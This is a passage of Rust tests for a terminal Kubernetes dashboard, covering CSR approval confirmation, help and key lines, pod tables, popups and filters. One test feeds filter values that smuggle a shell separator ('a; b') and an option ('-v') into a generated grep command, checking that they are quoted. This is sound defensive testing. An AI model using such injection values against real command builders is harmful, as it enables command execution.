            csr("approved", Some("u-approved"), &["Approved"]),
        ]));
        let mut app = on_certificates([list, not_installed()]);
        crate::app::give_ops(&mut app);
        app
    }

    fn select(app: &mut App, name: &str) {
        let at = app
            .certificates
            .iter()
            .position(|r| r.title() == format!("CSR · {name}"));
        app.selected = at.unwrap();
    }

    #[test]
    fn a_asks_about_the_waiting_request_of_the_row_and_about_nothing_else() {
        for (name, opens) in [
            ("waits", Some(("waits", "u-waits"))),
            (r"odd\u{1b}", Some(("odd\u{1b}", "u-odd"))),
            ("no-uid", None),
            ("approved", None),
        ] {
            let mut app = on_requests();
            select(&mut app, name);
            press(&mut app, 'a');
            let asked = app.op_requests.first().map(|r| r.op.clone());
            let op = opens.map(|(name, uid)| crate::ops::Op::ApproveCsr {
                name: name.into(),
                uid: uid.into(),
                approval: None,
            });
            assert_eq!(asked, op, "{name}");
        }
        let mut app = on_requests();
        let last = app.certificates.len() - 1;
        app.selected = app
            .certificates
            .iter()
            .position(|r| r.title().starts_with("kubeconfig"))
            .unwrap_or(last);
        press(&mut app, 'a');
        assert!(app.confirm.is_none(), "a certificate of the kubeconfig");
        let mut app = on_requests();
        select(&mut app, "waits");
        app.read_only = true;
        press(&mut app, 'a');
        assert!(app.confirm.is_none(), "read-only");
        // The same row number in another report is no request.
        let mut app = on_requests();
        select(&mut app, "waits");
        app.report = crate::app::Report::Versions;
        press(&mut app, 'a');
        assert!(app.confirm.is_none(), "another report");
    }

    #[test]
    fn an_approval_goes_out_only_after_the_name_is_typed() {
        use crate::app::{OpAnswer, Step, apply_op, saw_confirm};
        let mut app = on_requests();
        select(&mut app, "waits");
        press(&mut app, 'a');
        press(&mut app, 'q');
        assert!(!app.quit, "the name is asked for next");
        let approval = crate::approve::Approval {
            user: "jane".into(),
            groups: "devs".into(),
            names: None,
            signer: "s".into(),
            asks: "a".into(),
            ca: false,
            requester: "helpdesk".into(),
        };
        let checked = crate::ops::Checked {
            run: None,
            replica_sets: Ok(Default::default()),
            consequence: Some("c".into()),
            owner: None,
            undo: None,
            needs_name: true,
            plan: None,
            approval: Some(Box::new(approval)),
            changes: None,
            verdict: crate::ops::Verdict {
                allowed: true,
                message: "m".into(),
            },
        };
        apply_op(&mut app, 1, OpAnswer::Checked(Ok(checked)));
        saw_confirm(&mut app, true);
        both_show(
            &app,
            &[
                "User     jane ",
                "Groups   devs ",
                "Asks for a ",
                "Sent by  helpdesk ",
            ],
        );
        let steps = |app: &App| app.op_requests.iter().map(|r| r.step).collect::<Vec<_>>();
        for (typed, sent) in [
            ("wait", vec![Step::Check]),
            ("s", vec![Step::Check, Step::Send]),
        ] {
            typed.chars().for_each(|c| press(&mut app, c));
            enter(&mut app);
            assert_eq!(steps(&app), sent, "{typed}");
        }
        let mut app = on_requests();
        select(&mut app, "waits");
        app.marks = crate::marks::Marks::of(&[app.raw_context.as_str()]);
        press(&mut app, 'a');
        assert!(app.confirm.is_none() && app.name_prompt.is_some());
    }

    #[test]
    fn the_approve_key_is_named_only_on_a_request_that_waits() {
        let mut app = on_requests();
        for (name, named) in [("waits", true), ("approved", false)] {
            select(&mut app, name);
            for (w, h, keys) in [
                (
                    120,
                    36,
                    "  ←/→ report   j/k move   a approve   ? help   q quit",
                ),
                (80, 24, "  ←/→ report  j/k move  a approve  ? help  q quit"),
            ] {
                let line = screen(w, h, &app).pop().unwrap();
                assert_eq!(line.trim_end() == keys, named, "{line}");
                press(&mut app, '?');
                let help = screen(w, h, &app).join("\n");
                assert_eq!(
                    help.contains("a                 approve the request"),
                    named
                );
                press(&mut app, '?');
            }
        }
        select(&mut app, "waits");
        app.read_only = true;
        assert!(!screen(120, 36, &app).join("\n").contains("a approve"));
    }

    #[test]
    fn certificates_with_both_lists_denied_says_so_and_not_that_none_is_installed() {
        let denied = || broken(ApiFailure::Denied, "forbidden");
        let mut app = on_certificates([
            csrs(KindUpdate::Failed(denied())),
            cert_manager(KindUpdate::Failed(denied())),
        ]);
        both_show(
            &app,
            &[
                "─ Certificates · 2 ─",
                "│ Note  cert-manager Certificates are denied (403: list + watch).",
                "│ Note  CSRs are denied (403: list + watch), so requests are not shown.",
                "│▶✓ kubeconfig client certificate",
                "r try again",
            ],
        );
        assert!(!screen(80, 24, &app).join("\n").contains("not installed"));
        app.nodes_error = Some(denied());
        app.pods_error = Some(denied());
        app.drain.stale = true;
        refresh_reports(&mut app);
        let text = screen(120, 36, &app).join("\n");
        assert!(text.contains("Certificates · 2") && !text.contains("out of date"));
    }

    #[test]
    fn certificates_waits_for_its_lists_and_says_when_there_is_nothing() {
        let mut app = on_certificates([pending(&[]), pending(&[])]);
        both_show(&app, &["Reading certificates…", "$ kubectl get csr "]);
        app.overview.as_mut().unwrap().certs.clear();
        let id = app.reports.id;
        crate::app::apply_reports(&mut app, id, not_installed());
        refresh_reports(&mut app);
        both_show(
            &app,
            &[
                "No certificate to show.",
                "cert-manager is not installed.",
                "1-6 tabs",
            ],
        );
    }

    #[test]
    fn certificates_of_one_namespace_say_so_and_long_lists_keep_the_note_row() {
        let tls = from_value(json!({
            "apiVersion": "cert-manager.io/v1", "kind": "Certificate",
            "metadata": {"name": "x".repeat(200), "namespace": "shop"},
            "status": {"conditions": [{"type": "Ready", "status": "False"}]}}));
        let installed = cert_manager(KindUpdate::Listed(vec![tls.unwrap()]));
        let mut app = on_certificates([pending(&[]), installed]);
        app.fallback = Some(crate::k8s::Fallback {
            namespace: "shop".into(),
            reason: "denied".into(),
        });
        both_show(
            &app,
            &[
                "─ Certificates · 3 · cert-manager in namespace shop ─",
                "│▶× cert-manager shop/xxx",
                "… not ready",
                "× Not ready: cert-manager has no valid certificate for it right now.",
            ],
        );
        let names: Vec<String> = (0..60).map(|i| format!("csr-{i:02}")).collect();
        let names: Vec<&str> = names.iter().map(String::as_str).collect();
        let mut app = on_certificates([pending(&names), not_installed()]);
        press(&mut app, 'G');
        both_show(
            &app,
            &["│▶✓ kubeconfig cluster CA", "cert-manager is not installed"],
        );
        assert!(!screen(80, 24, &app).join("\n").contains("kubeadm"));
    }

    #[test]
    fn help_over_waste_names_only_the_report_keys() {
        let mut app = on_waste(&[], &["orphan"]);
        let keys = ("On Analysis".into(), vec!["← →".into()]);
        assert_eq!(help_group(&mut app), keys);
    }

    #[test]
    fn help_over_capacity_names_only_the_report_keys() {
        let mut app = on_capacity();
        let keys = ("On Analysis".into(), vec!["← →".into()]);
        assert_eq!(help_group(&mut app), keys);
    }

    #[test]
    fn help_over_drain_safety_names_enter_and_over_a_nodes_pods_esc() {
        let mut app = on_drain();
        assert_eq!(
            help_group(&mut app),
            ("On Analysis".into(), vec!["← →".into(), "Enter".into()])
        );
        enter(&mut app);
        assert_eq!(
            help_group(&mut app),
            ("In a node's pods".into(), vec!["Esc".into()])
        );
        assert!(
            !help_rows(&mut app, 80, 24)
                .iter()
                .any(|r| r.contains("1-6"))
        );
    }

    #[test]
    fn help_names_only_the_keys_of_each_tab() {
        let mut app = on_problems();
        app.nodes = vec![kind_node("n1")];
        for (tab, title, keys) in [
            (Tab::Overview, "", &[][..]),
            (Tab::Nodes, "On Nodes", &["Enter", "Esc", "/", "d · y", "P"]),
            (
                Tab::Problems,
                "On Problems",
                &["Enter", "Esc", "l", "d · y"],
            ),
        ] {
            app.tab = tab;
            let (own, listed) = help_group(&mut app);
            assert_eq!(
                (own.as_str(), &listed[..]),
                (
                    title,
                    &keys.iter().map(|k| (*k).to_owned()).collect::<Vec<_>>()[..]
                )
            );
        }
        app.tab = Tab::Overview;
        assert!(
            !help_rows(&mut app, 80, 24)
                .iter()
                .any(|r| r.contains("j k"))
        );
    }

    #[test]
    fn help_before_the_first_load_names_no_key_of_the_tab() {
        let mut app = blank();
        app.failure = Some(Failure {
            kind: ApiFailure::Unreachable,
            text: "refused".into(),
        });
        for tab in crate::app::TABS {
            app.tab = tab;
            assert_eq!(
                help_rows(&mut app, 80, 24),
                [
                    "  Everywhere",
                    "  1-6 · Tab         switch tab",
                    "  x                 switch context",
                    "  r · C             try again · copy $ line",
                    "  ? · q             help · quit",
                ]
            );
        }
    }

    #[test]
    fn help_leaves_out_the_row_keys_when_the_table_has_no_row() {
        let mut app = connected();
        for (tab, keys) in [
            (Tab::Nodes, ""),
            (Tab::Problems, ""),
            (Tab::Pods, "Esc|/|n"),
            (Tab::Resources, "← →|Shift+← →|Esc|/|n"),
        ] {
            app.tab = tab;
            assert_eq!(help_group(&mut app).1.join("|"), keys);
            let all = help_rows(&mut app, 80, 24).join("\n");
            assert!(!all.contains("j k"), "{all}");
        }
        let mut filtered = on_pods();
        filtered.filter = "no-such-pod".into();
        assert_eq!(help_group(&mut filtered).1.join("|"), "Esc|/|n");
    }

    #[test]
    fn help_on_resources_follows_the_kind_and_never_names_l() {
        use crate::k8s::KindId;
        let mut app = connected();
        app.tab = Tab::Resources;
        app.resources.listed = true;
        app.resources.rows = vec![crate::k8s::TableRow {
            namespace: Some("lab".into()),
            name: "web".into(),
            cells: vec!["web".into(); 6],
            ..Default::default()
        }];
        for (kind, keys) in [
            (KindId::Deployment, "← →|Shift+← →|Enter|Esc|/|n|d · y"),
            (KindId::StorageClass, "← →|Shift+← →|Enter|Esc|/|y"),
            (KindId::Role, "← →|Shift+← →|Esc|/|n"),
            (KindId::Event, "← →|Shift+← →|Enter|Esc|/|n"),
        ] {
            app.resources.kind = kind;
            let (title, listed) = help_group(&mut app);
            assert_eq!(
                (title.as_str(), listed.join("|").as_str()),
                ("On Resources", keys)
            );
        }
    }

    #[test]
    fn help_on_resources_names_the_filter_only_where_the_kind_has_a_table() {
        use crate::k8s::ApiFailure::{Denied, LoginExpired, NotFound, Unreachable, Unreadable};
        let mut app = connected();
        app.tab = Tab::Resources;
        let without = "← →|Shift+← →|Esc|n";
        let with = "← →|Shift+← →|Esc|/|n";
        assert_eq!(help_group(&mut app).1.join("|"), with, "loading");
        app.resources.listed = true;
        assert_eq!(help_group(&mut app).1.join("|"), with, "empty");
        for (kind, keys) in [
            (Denied, without),
            (NotFound, without),
            (LoginExpired, without),
            (Unreachable, without),
            (Unreadable, with),
        ] {
            let why = format!("{kind:?}");
            let text = "boom".into();
            app.resources.error = Some(crate::k8s::Failure { kind, text });
            assert_eq!(help_group(&mut app).1.join("|"), keys, "{why}");
        }
    }

    #[test]
    fn help_on_resources_names_no_row_key_while_a_failure_stands_in_place_of_the_table() {
        use crate::k8s::ApiFailure::{Denied, LoginExpired, NotFound, Unreachable, Unreadable};
        use crate::k8s::KindId;
        let mut app = connected();
        app.tab = Tab::Resources;
        app.resources.listed = true;
        app.resources.rows = vec![crate::k8s::TableRow {
            namespace: Some("lab".into()),
            name: "web".into(),
            cells: vec!["web".into(); 6],
            ..Default::default()
        }];
        let failed = "← →|Shift+← →|Esc|n";
        for (kind, deployments, events, moves) in [
            (Denied, failed, failed, false),
            (NotFound, failed, failed, false),
            (LoginExpired, failed, failed, false),
            (Unreachable, failed, failed, false),
            (
                Unreadable,
                "← →|Shift+← →|Enter|Esc|/|n|d · y",
                "← →|Shift+← →|Enter|Esc|/|n",
                true,
            ),
        ] {
            let why = format!("{kind:?}");
            let text = "boom".into();
            app.resources.error = Some(crate::k8s::Failure { kind, text });
            for (id, keys) in [(KindId::Deployment, deployments), (KindId::Event, events)] {
                app.resources.kind = id;
                assert_eq!(help_group(&mut app).1.join("|"), keys, "{why} {id:?}");
                let all = help_rows(&mut app, 80, 24).join("\n");
                assert_eq!(all.contains("j k"), moves, "{why} {id:?}\n{all}");
            }
        }
    }

    #[test]
    fn help_in_a_view_leaves_out_the_tab_and_context_keys() {
        let mut app = on_logs(&["crash"], 36);
        press(&mut app, 'l');
        answer(&mut app, &["one"]);
        assert_eq!(
            help_group(&mut app),
            (
                "In a log view".into(),
                vec!["Esc".into(), "/".into(), "p".into(), "T · S".into()]
            )
        );
        let all = help_rows(&mut app, 80, 24).join("\n");
        assert!(
            !all.contains("switch tab") && !all.contains("switch context"),
            "{all}"
        );
        app.log = None;
        press(&mut app, 'd');
        assert_eq!(
            help_group(&mut app),
            ("In a describe view".into(), vec!["Esc".into()])
        );
        app.describe = None;
        press(&mut app, 'y');
        assert_eq!(
            help_group(&mut app),
            ("In a YAML view".into(), vec!["Esc".into()])
        );
        app.yaml.as_mut().unwrap().doc = Some(crate::yaml::YamlDoc {
            hidden: true,
            lines: vec![],
        });
        assert_eq!(help_group(&mut app).1, ["Esc", "v"]);
    }

    #[test]
    fn help_over_a_popup_or_a_picker_names_its_keys() {
        let mut app = on_pods();
        app.detail = true;
        assert_eq!(
            help_group(&mut app),
            (
                "In a popup".into(),
                vec!["Esc".into(), "l".into(), "d · y".into()]
            )
        );
        app.detail = false;
        press(&mut app, 'n');
        assert_eq!(
            help_group(&mut app),
            ("In a picker".into(), vec!["Enter".into(), "Esc".into()])
        );
        app.picker = None;
        crate::app::open_contexts(
            &mut app,
            Ok((vec!["a".into()], Clashes::new())),
            Default::default(),
            "a",
        );
        assert_eq!(help_group(&mut app).0, "In a picker");
    }

    #[test]
    fn shows_terminal_too_small_below_80_by_24() {
        let rows = screen(50, 12, &blank());
        let trimmed: Vec<&str> = rows.iter().map(|r| r.trim()).collect();
        assert!(trimmed.contains(&"Terminal too small"));
        assert!(trimmed.contains(&"now: 50 × 12"));
        assert!(
            screen(79, 24, &blank())
                .iter()
                .any(|r| r.contains("Terminal too small"))
        );
    }
    fn kind_pod(ns: &str, name: &str, status: &str, health: Health) -> PodRow {
        PodRow {
            namespace: ns.into(),
            name: name.into(),
            ready: "1/1".into(),
            status: status.into(),
            health,
            created: Some(Timestamp::UNIX_EPOCH),
            node: "k8rs-control-plane".into(),
            ip: "10.244.0.7".into(),
            containers: vec![Default::default()],
            ..PodRow::default()
        }
    }

    fn on_pods() -> App {
        let mut app = connected();
        app.now = Timestamp::from_second(300).unwrap();
        app.overview.as_mut().unwrap().namespaces =
            Ok(vec!["default".into(), "demo".into(), "shop".into()]);
        app.tab = Tab::Pods;
        app.pods = vec![
            kind_pod("demo", "api", "CrashLoopBackOff", Health::Failing),
            kind_pod("demo", "web-b695798d4-4jqz9", "Running", Health::Fine),
            kind_pod("shop", "worker", "Pending", Health::Waiting),
        ];
        app
    }

    #[test]
    fn fit_hints_drops_whole_hints_from_the_right_and_keeps_the_tail() {
        let pods = hints_of(Tab::Pods);
        for width in [30, 77, 117] {
            let line = fit_hints(&pods, width, "  ");
            assert!(line.ends_with("? help  q quit"), "{width}: {line}");
            assert!(line.chars().count() <= width.max(14), "{width}: {line}");
            assert!(
                line.split("  ").all(|h| pods.contains(&h)),
                "{width}: {line}"
            );
        }
        assert_eq!(
            fit_hints(&pods, 77, "  "),
            "l logs  d describe  y YAML  ⏎ detail  / filter  n namespace  ? help  q quit"
        );
        assert_eq!(
            fit_hints(&pods, 117, "   "),
            "l logs   d describe   y YAML   ⏎ detail   / filter   n namespace   j/k move   b sort   ? help   q quit"
        );
        assert_eq!(
            fit_hints(&["a", "? help", "q quit"], 3, "  "),
            "? help  q quit"
        );
    }

    #[test]
    fn resources_key_line_gives_up_the_group_hint_at_80_columns() {
        let mut app = connected();
        app.tab = Tab::Resources;
        app.resources.listed = true;
        app.resources.rows = vec![crate::k8s::TableRow {
            namespace: Some("lab".into()),
            name: "web".into(),
            created: None,
            cells: vec!["web".into(); 6],
            ages: Vec::new(),
            ..Default::default()
        }];
        let rows = screen(80, 24, &app);
        assert_eq!(
            rows[23].trim_end(),
            "  ←/→ kind  j/k move  d describe  y YAML  / filter  n namespace  ? help  q quit"
        );
        assert_eq!(
            screen(120, 36, &app)[35].trim_end(),
            "  ←/→ kind   ⇧←/→ group   j/k move   d describe   y YAML   / filter   n namespace   ? help   q quit"
        );
        assert_eq!(
            rows[22].split("  ").next().unwrap(),
            " $ kubectl get deployments -A"
        );
    }

    #[test]
    fn the_filter_prompt_and_the_picker_keep_their_own_key_lines_on_resources() {
        let mut app = connected();
        app.tab = Tab::Resources;
        app.typing = true;
        assert_eq!(hints(&app)[0], "type to filter");
        app.typing = false;
        app.help = true;
        assert_eq!(hints(&app), ["? close help", "q quit"]);
    }

    #[test]
    fn pods_key_line_at_80x24_ends_in_q_quit() {
        let rows = screen(80, 24, &on_pods());
        assert_eq!(
            rows[23].trim_end(),
            "  l logs  d describe  y YAML  ⏎ detail  / filter  n namespace  ? help  q quit"
        );
    }

    fn hints_of(tab: Tab) -> Vec<&'static str> {
        let mut app = on_pods();
        app.tab = tab;
        hints(&app)
    }

    #[test]
    fn pods_table_draws_kubectl_columns_at_both_widths() {
        let app = on_pods();
        let wide = screen(120, 36, &app);
        assert!(wide[3].starts_with("╭─ Pods · all namespaces · 3 ─"));
        assert!(wide[3].ends_with(" / filter · n namespace ─╮"));
        assert!(
            wide[4]
                .starts_with("│ NAMESPACE NAME                READY STATUS           RESTARTS AGE")
        );
        assert!(
            wide[5]
                .starts_with("│▶demo      api                 1/1   CrashLoopBackOff 0        5m ")
        );
        assert!(wide[7].starts_with("│ shop      worker              1/1   Pending "));
        assert_eq!(
            wide[34].trim_end(),
            " $ kubectl get pods -A                                                                                   kubectl parity"
        );
        assert!(wide[35].starts_with(
            "  l logs   d describe   y YAML   ⏎ detail   / filter   n namespace   j/k move   b sort   ? help   q quit"
        ));
        let narrow = screen(80, 24, &app);
        assert!(narrow[3].starts_with("╭─ Pods · all namespaces · 3 ──────"));
        assert!(!narrow[3].contains("/ filter"));
        assert!(narrow[5].starts_with("│▶demo      api "));
    }

    #[test]
    fn pod_age_follows_the_clock_of_the_draw() {
        let mut app = on_pods();
        app.now = Timestamp::from_second(7_200).unwrap();
        assert!(screen(120, 36, &app)[5].contains(" 120m"));
    }

    #[test]
    fn pod_detail_explains_the_status_and_follows_the_filter() {
        let mut app = on_pods();
        app.filter = "a".into();
        app.selected = 0;
        app.detail = true;
        app.problems.findings = sample_findings();
        for (w, h) in [(120, 36), (80, 24)] {
            let rows = screen(w, h, &app);
            let all = rows.join("\n");
            assert!(all.contains("╭─ Pod · demo/api ─"), "{all}");
            assert!(all.contains("Status     CrashLoopBackOff"));
            assert!(all.contains("What it means"));
            assert!(all.contains("It crashed (exit code 1); Kubernetes waits longer"));
            assert!(all.contains("Where      node k8rs-control-plane   pod IP 10.244.0.7"));
            assert!(all.contains("$ kubectl describe pod api -n demo"));
            let h = usize::from(h);
            assert!(rows[h - 2].starts_with(" $ kubectl describe pod api -n demo"));
            assert!(rows[h - 1].starts_with("  esc close"));
        }
    }

    #[test]
    fn a_popup_lists_the_keys_of_its_object_under_a_rule() {
        let mut node = on_nodes(vec![kind_node("n1")]);
        let mut pod = on_pods();
        let mut problem = on_problems();
        let mut job = on_problems();
        job.problems.findings[0].kind = crate::rules::Kind::Job;
        for app in [&mut node, &mut pod, &mut problem, &mut job] {
            app.detail = true;
        }
        for (app, keys) in [
            (&node, Some("│  d describe   y YAML  ")),
            (&pod, Some("│  l logs     d describe   y YAML  ")),
            (&problem, Some("│  l logs     d describe   y YAML  ")),
            (&job, None),
        ] {
            for (w, h) in [(120, 36), (80, 24), (120, 24)] {
                let rows = screen(w, h, app);
                let end = rows.iter().position(|r| r.contains(" esc close ─╯"));
                let end = end.unwrap();
                match keys {
                    Some(keys) => {
                        assert!(rows[end - 1].contains(keys), "{}", rows.join("\n"));
                        assert!(rows[end - 2].contains("├──"), "{}", rows.join("\n"));
                        assert!(rows[end - 2].contains("──┤"));
                    }
                    None => assert!(!rows.join("\n").contains('├')),
                }
            }
        }
    }

    #[test]
    fn the_popups_of_a_pod_name_its_owner_after_where_it_runs() {
        let pod = k8s_openapi::serde_json::json!({"metadata": {"name": "api", "namespace": "demo",
            "ownerReferences": [{"apiVersion": "apps/v1", "kind": "StatefulSet", "name": "api",
                "uid": "u", "controller": true}]}});
        let objs = vec![k8s_openapi::serde_json::from_value(pod).unwrap()];
        for (mut app, label) in [
            (on_pods(), "  Owner      "),
            (on_problems(), "  Owner       "),
        ] {
            app.pod_objs = objs.clone();
            app.detail = true;
            for (w, h) in [(120, 36), (80, 24)] {
                let rows = screen(w, h, &app);
                let all = rows.join("\n");
                let at = rows.iter().position(|r| r.contains("Owner"));
                let at = at.unwrap_or_else(|| panic!("no Owner row: {all}"));
                assert!(
                    rows[at].contains(&format!("{label}StatefulSet demo/api  ")),
                    "{all}"
                );
                if let Some(place) = rows.iter().position(|r| r.contains("  Where ")) {
                    assert_eq!(at, place + 1, "{all}");
                }
            }
        }
        let mut job = on_problems();
        job.problems.findings[0].kind = crate::rules::Kind::Job;
        job.detail = true;
        assert!(!screen(120, 36, &job).join("\n").contains("Owner"));
    }

    #[test]
    fn a_popup_that_is_too_high_gives_up_container_rows_and_keeps_its_keys() {
        let mut app = on_pods();
        app.detail = true;
        app.pods[0].containers = (0..9)
            .map(|i| crate::k8s::ContainerRow {
                name: format!("c{i}"),
                ..Default::default()
            })
            .collect();
        let all = screen(80, 24, &app).join("\n");
        for kept in ["Status", "c0", "    …", "Where", "Next step", "l logs"] {
            assert!(all.contains(kept), "{kept}: {all}");
        }
        assert!(!all.contains("c8"), "{all}");
        app.pods[0].containers.truncate(1);
        assert!(!screen(80, 24, &app).join("\n").contains("    …"));
    }

    #[test]
    fn a_popup_text_that_is_too_long_is_cut_with_a_mark_and_keeps_its_end() {
        let part = |name: &str, n: usize| -> Vec<Line<'static>> {
            (0..n).map(|i| Line::raw(format!("{name}{i}"))).collect()
        };
        let fit = |top, cut, room| -> Vec<String> {
            let text = PopupText {
                top: part("t", top),
                cut: part("c", cut),
                place: part("p", 1),
                end: part("e", 2),
            };
            let lines = fit_popup(text, true, room);
            lines.iter().map(|l| l.to_string().trim().into()).collect()
        };
        assert_eq!(fit(2, 2, 7), ["t0", "t1", "c0", "c1", "p0", "e0", "e1"]);
        assert_eq!(fit(2, 3, 7), ["t0", "t1", "c0", "…", "p0", "e0", "e1"]);
        assert_eq!(
            fit(5, 3, 8),
            ["t0", "t1", "t2", "t3", "…", "p0", "e0", "e1"]
        );
        assert_eq!(fit(5, 3, 7), ["t0", "t1", "t2", "…", "p0", "e0", "e1"]);
        assert_eq!(fit(5, 3, 6), ["t0", "t1", "t2", "…", "e0", "e1"]);
        assert_eq!(fit(5, 3, 5), ["t0", "t1", "t2", "e0", "e1"]);
        assert_eq!(fit(5, 3, 4), ["t0", "t1", "e0", "e1"]);
        assert_eq!(fit(1, 3, 3), ["t0", "e0", "e1"]);
    }

    #[test]
    fn the_popup_of_a_problem_keeps_its_status_and_meaning_under_three_notes() {
        let denied = Failure {
            kind: ApiFailure::Denied,
            text: "forbidden".into(),
        };
        let mut app = on_problems();
        app.detail = true;
        let without = screen(80, 24, &app);
        app.events_error = Some(denied.clone());
        app.jobs_error = Some(denied.clone());
        app.hpas_error = Some(denied);
        let rows = screen(80, 24, &app);
        let all = rows.join("\n");
        let at = rows
            .iter()
            .position(|r| r.contains("  Status      × error"));
        let at = at.unwrap_or_else(|| panic!("{all}"));
        assert!(rows[at + 1].contains("  What it means"), "{all}");
        assert!(
            rows[at + 2].contains("    It crashed (exit code 1)"),
            "{all}"
        );
        for kept in [
            "Next step",
            "$ kubectl logs api -n demo --previous",
            "l logs",
        ] {
            assert!(all.contains(kept), "{kept}: {all}");
        }
        assert!(rows[4].contains("Note  Events are denied"), "{all}");
        // Without notes the first row of the table stays above it.
        assert!(without[4].contains("demo/api"), "{}", without.join("\n"));
        assert!(
            without[5].contains("─ Problem · demo/api"),
            "{}",
            without.join("\n")
        );
    }

    #[test]
    fn the_dollar_line_greps_for_the_filter_as_typed() {
        for (filter, grep) in [
            ("web", "grep -i web"),
            ("a b", "grep -i 'a b'"),
            ("-v", "grep -i -- -v"),
            ("a.b", "grep -iF a.b"),
            ("a; b", "grep -i 'a; b'"),
        ] {
            let mut app = on_pods();
            app.filter = filter.into();
            assert_eq!(command(&app), format!("kubectl get pods -A | {grep}"));
        }
    }

    #[test]
    fn a_sort_is_named_in_the_title_and_in_the_command_before_the_filter() {
        let age = "--sort-by=.metadata.creationTimestamp";
        let restarts = "--sort-by='.status.containerStatuses[0].restartCount'";
        let mut app = on_pods();
        for (title, flag) in [(" · by restarts", restarts), (" · newest first", age)] {
            press(&mut app, 'b');
            for (w, h) in [(120, 36), (80, 24)] {
                let rows = screen(w, h, &app);
                let want = format!("╭─ Pods · all namespaces · 3{title} ─");
                assert!(rows[3].starts_with(&want), "{}", rows[3]);
            }
            app.scope = Some("demo".into());
            app.filter = "web".into();
            let row = &screen(80, 24, &app)[3];
            let want = format!("╭─ Pods · namespace demo · 1 of 2 match{title} ─");
            assert!(row.starts_with(&want), "{row}");
            let list = format!("kubectl get pods -n demo {flag}");
            assert_eq!(command(&app), format!("{list} | grep -i web"));
            app.filter = "app=web".into();
            assert_eq!(command(&app), format!("{list} -l app=web"));
            (app.scope, app.filter) = (None, String::new());
            assert_eq!(command(&app), format!("kubectl get pods -A {flag}"));
        }
        press(&mut app, 'b');
        assert_eq!(command(&app), "kubectl get pods -A");
        assert!(screen(120, 36, &app)[3].starts_with("╭─ Pods · all namespaces · 3 ──"));
    }

    #[test]
    fn a_pods_title_that_is_too_long_is_cut_before_the_keys() {
        let mut app = on_pods();
        app.scope = Some("n".repeat(63));
        app.filter = "web".into();
        press(&mut app, 'b');
        let row = &screen(120, 36, &app)[3];
        assert!(
            row.contains("… ") && row.ends_with(" / filter · n namespace ─╮"),
            "{row}"
        );
        let row = &screen(80, 24, &app)[3];
        assert!(row.ends_with("… ╮") || row.ends_with("… ─╮"), "{row}");
    }

    #[test]
    fn filter_prompt_counts_matches_and_greps_in_the_command() {
        let mut app = on_pods();
        app.typing = true;
        app.filter = "WEB".into();
        let rows = screen(80, 24, &app);
        assert!(rows[3].starts_with("╭─ Pods · all namespaces · 1 of 3 match ─"));
        assert!(rows[5].starts_with("│▶demo      web-b695798d4-4jqz9 "));
        assert!(rows[19].starts_with("│ / WEB█ "));
        assert!(rows[22].starts_with(" $ kubectl get pods -A | grep -i WEB "));
        assert_eq!(
            rows[23].trim_end(),
            "  type to filter  ⏎ keep filter  esc clear  ↑↓ move"
        );
        app.filter = "zzz".into();
        let all = screen(80, 24, &app).join("\n");
        assert!(all.contains("No pod name contains \"zzz\"."));
    }

    const SERVICE: &str = "a-service-name-that-leaves-no-room-for-every-column-at-120";

    // 30 Services with `app=web` and one with `app=db`; the last one with `app=web` ends in `-30`.
    fn on_services() -> App {
        let service = |i: usize, app: &str| crate::k8s::TableRow {
            namespace: Some("lab".into()),
            name: format!("{SERVICE}-{i:02}"),
            cells: ["ClusterIP", "10.96.0.1", "<none>", "80/TCP"]
                .map(String::from)
                .into(),
            labels: [("app".to_owned(), app.to_owned())].into(),
            ..Default::default()
        };
        let mut app = connected();
        app.tab = Tab::Resources;
        app.resources.kind = crate::k8s::KindId::Service;
        app.resources.rows = (1..=30).map(|i| service(i, "web")).collect();
        app.resources.rows.push(service(31, "db"));
        app.resources.listed = true;
        app
    }

    fn press_key(app: &mut App, code: ratatui::crossterm::event::KeyCode) {
        use ratatui::crossterm::event::{KeyEvent, KeyModifiers};
        crate::app::handle_key(app, KeyEvent::new(code, KeyModifiers::NONE));
    }

    #[test]
    fn the_resources_prompt_shows_the_typed_text_under_the_note_and_the_last_row() {
        use ratatui::crossterm::event::KeyCode::{Char, Enter, Esc};
        for (w, h, prompt) in [(80, 24, 16), (120, 36, 23)] {
            let mut app = on_services();
            let before = screen(w, h, &app);
            assert!(before[5].contains("Services · svc · all namespaces · 31 ─"));
            assert!(before[prompt].starts_with("│ → "), "{before:#?}");

            press(&mut app, '/');
            let rows = screen(w, h, &app);
            let empty = "│ / █ a name, or a label: app=web ";
            assert!(rows[prompt].starts_with(empty), "{rows:#?}");
            assert!(rows[5].contains(" · all namespaces · 31 ─"), "{rows:#?}");

            "app=web,".chars().for_each(|c| press(&mut app, c));
            for (cursor, next) in [("█", Enter), (" ", Char('G'))] {
                let rows = screen(w, h, &app);
                let typed = format!("│ / app=web,{cursor} ");
                assert!(rows[prompt].starts_with(&typed), "{rows:#?}");
                let title = " · all namespaces · 30 of 31 match ─";
                assert!(rows[5].contains(title), "{rows:#?}");
                assert!(rows[prompt - 1].starts_with("│ → "), "{rows:#?}");
                press_key(&mut app, next);
            }

            let rows = screen(w, h, &app);
            assert!(rows[prompt - 2].starts_with("│▶"), "{rows:#?}");
            assert_eq!(app.selected, 29);
            assert!(rows[prompt - 1].starts_with("│ → "), "{rows:#?}");

            press_key(&mut app, Esc);
            assert_eq!(screen(w, h, &app), before, "Esc takes the prompt away");
        }
    }

    #[test]
    fn the_resources_prompt_stays_without_a_match_and_while_the_kind_is_not_listed() {
        for (w, h, last) in [(80, 24, 19), (120, 36, 31)] {
            let mut app = on_services();
            press(&mut app, '/');
            "zz ".chars().for_each(|c| press(&mut app, c));
            let rows = screen(w, h, &app);
            assert!(rows[last].starts_with("│ / zz █ "), "{rows:#?}");
            assert!(rows[5].contains(" · all namespaces · 0 of 31 match ─"));
            assert!(rows.join("\n").contains("No name contains \"zz \"."));

            app.resources.rows.clear();
            app.resources.listed = false;
            let rows = screen(w, h, &app);
            assert!(rows[last].starts_with("│ / zz █ "), "{rows:#?}");
            assert!(!rows[5].contains("match"), "{rows:#?}");
            assert!(rows.join("\n").contains("◌ Loading services…"));

            app.resources.error = Some(crate::k8s::Failure {
                kind: crate::k8s::ApiFailure::Denied,
                text: "services is forbidden".into(),
            });
            let rows = screen(w, h, &app);
            assert!(rows[last].starts_with("│ / zz █ "), "{rows:#?}");
            assert!(rows.join("\n").contains("r  try again"), "{rows:#?}");
        }
    }

    #[test]
    fn a_kept_filter_takes_no_row_from_a_long_403_block() {
        use ratatui::crossterm::event::KeyCode::Enter;
        let mut app = on_services();
        app.resources.kind = crate::k8s::KindId::HttpRoute;
